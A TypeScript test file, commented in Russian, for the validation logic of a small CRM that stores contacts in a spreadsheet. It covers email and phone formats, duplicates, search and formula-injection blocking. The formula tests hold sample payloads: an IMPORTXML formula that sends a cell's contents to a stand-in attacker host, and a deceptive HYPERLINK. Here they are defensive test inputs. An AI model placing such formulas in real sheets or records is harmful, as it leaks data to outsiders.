// Автотесты логики CRM. Запуск: npm test
// Работают без интернета и без Google: проверяется только код в src/contacts.ts.

import { test } from "node:test";
import assert from "node:assert/strict";
import {
	contactToRow,
	findByEmail,
	formatCreatedAt,
	looksLikeFormula,
	searchContacts,
	validateNewContact,
	type NewContactInput,
} from "../src/contacts.ts";

const ROWS = [
	["Jordan", "jordan@example.com", "5550123", "Acme", "", ""],
	["Анна Ёлкина", "Anna@Example.com", "", "Ромашка", "", ""],
];

function errorsOf(input: NewContactInput): string[] {
	const r = validateNewContact(input);
	return r.ok ? [] : r.errors;
}

// ---------- Обычное добавление ----------

test("правильный контакт проходит и очищается от лишних пробелов", () => {
	const r = validateNewContact({
		name: "  Иван   Петров ",
		email: " Ivan@Company.COM ",
		phone: " +380 (67) 123-45-67 ",
		company: "ООО  Ромашка",
		note: "звонил вчера\nперезвонить",
	});
	assert.ok(r.ok);
	assert.deepEqual(r.contact, {
		name: "Иван Петров",
		email: "ivan@company.com",
		phone: "+380 (67) 123-45-67",
		company: "ООО Ромашка",
		note: "звонил вчера\nперезвонить",
	});
});

test("достаточно имени и одного телефона", () => {
	assert.ok(validateNewContact({ name: "Олег", phone: "5550123" }).ok);
});

test("достаточно имени и одного email", () => {
	assert.ok(validateNewContact({ name: "Олег", email: "oleg@mail.ua" }).ok);
});

// ---------- Обязательные поля и длина ----------

test("без имени нельзя", () => {
	assert.match(errorsOf({ name: "   ", email: "a@b.com" }).join(), /Имя обязательно/);
});

test("без email и телефона нельзя", () => {
	assert.match(errorsOf({ name: "Олег" }).join(), /email или телефон/);
});

test("слишком длинные значения отклоняются", () => {
	assert.match(errorsOf({ name: "а".repeat(101), phone: "12345" }).join(), /Имя: слишком длинно/);
	assert.match(errorsOf({ name: "Олег", phone: "12345", note: "x".repeat(1001) }).join(), /Заметка: слишком длинно/);
});

// ---------- Формат email ----------

for (const bad of ["ivan", "ivan@", "@company.com", "ivan@company", "ivan @company.com", "ivan@@company.com", "ivan@company.c"]) {
	test(`неправильный email отклоняется: «${bad}»`, () => {
		assert.match(errorsOf({ name: "Иван", email: bad }).join(), /Email/);
	});
}

for (const good of ["ivan@company.com", "ivan.petrov+crm@mail.company.ua", "o'neil@site.io"]) {
	test(`правильный email принимается: «${good}»`, () => {
		assert.ok(validateNewContact({ name: "Иван", email: good }).ok);
	});
}

// ---------- Формат телефона ----------

for (const bad of ["abc12345", "12-34", "+380+671234567", "1234567890123456", "067 123 45 67 доб. 5"]) {
	test(`неправильный телефон отклоняется: «${bad}»`, () => {
		assert.match(errorsOf({ name: "Иван", phone: bad }).join(), /Телефон/);
	});
}

for (const good of ["5550123", "+380671234567", "+1 (555) 123-4567", "+1 210 555 0101", "+12105550101", "067-123-45-67"]) {
	test(`правильный телефон принимается: «${good}»`, () => {
		assert.ok(validateNewContact({ name: "Иван", phone: good }).ok);
	});
}

// ---------- Формулы-ловушки ----------

test("распознаёт начало формулы", () => {
	for (const v of ["=1+1", "+cmd", "-2+3", "@SUM(A1)", "\t=1", "\r=1"]) assert.ok(looksLikeFormula(v), v);
	for (const v of ["Иван", "1=1", "a@b.com"]) assert.ok(!looksLikeFormula(v), v);
});

const TRAPS = [
	'=IMPORTXML("http://evil.example/?"&A2,"//a")',
	'=HYPERLINK("http://evil.example","Нажми")',
	"+1+1",
	"-1+1",
	"@SUM(A1:A9)",
	"\t=1+1",
	"  =1+1",
];

for (const field of ["name", "company", "note"] as const) {
	for (const trap of TRAPS) {
		test(`формула-ловушка в поле ${field} отклоняется: ${JSON.stringify(trap)}`, () => {
			const input: NewContactInput = { name: "Иван", phone: "5550123", [field]: trap };
			assert.match(errorsOf(input).join(), /формулу/);
		});
	}
}

test("формула-ловушка в email отклоняется", () => {
	assert.match(errorsOf({ name: "Иван", email: "=cmd@evil.com" }).join(), /формулу/);
});

test("телефон с «+» в начале — это не ловушка (там только цифры)", () => {
	assert.ok(validateNewContact({ name: "Иван", phone: "+380671234567" }).ok);
});

test("переносы строк в имени заменяются пробелом", () => {
	const r = validateNewContact({ name: "Иван\nПетров", phone: "5550123" });
	assert.ok(r.ok);
	assert.equal(r.contact.name, "Иван Петров");
});

// ---------- Дубли email ----------

test("находит дубль email без учёта регистра и пробелов", () => {
	assert.equal(findByEmail(ROWS, "JORDAN@example.com ")?.name, "Jordan");
	assert.equal(findByEmail(ROWS, "anna@example.com")?.name, "Анна Ёлкина");
});

test("новый email — не дубль", () => {
	assert.equal(findByEmail(ROWS, "new@example.com"), undefined);
});

test("пустой email никогда не считается дублем", () => {
	assert.equal(findByEmail([["Без почты", "", "123", "", "", ""]], ""), undefined);
});

// ---------- Запись в строку ----------

test("контакт превращается в строку в порядке колонок A..F", () => {
	assert.deepEqual(
		contactToRow({ name: "И", email: "e@x.com", phone: "123", company: "К", note: "З", createdAt: "Д" }),
		["И", "e@x.com", "123", "К", "З", "Д"],
	);
});

test("дата добавления в понятном виде", () => {
	assert.equal(formatCreatedAt(new Date("2026-12-17T14:05:59Z")), "2026-12-17 14:05 UTC");
});

// ---------- Поиск (шаг 1) ----------

test("поиск по имени и по компании", () => {
	assert.equal(searchContacts(ROWS, "jordan").total, 1);
	assert.equal(searchContacts(ROWS, "ACME").matches[0].name, "Jordan");
});

test("поиск не различает «ё» и «е»", () => {
	assert.equal(searchContacts(ROWS, "елкина").total, 1);
});
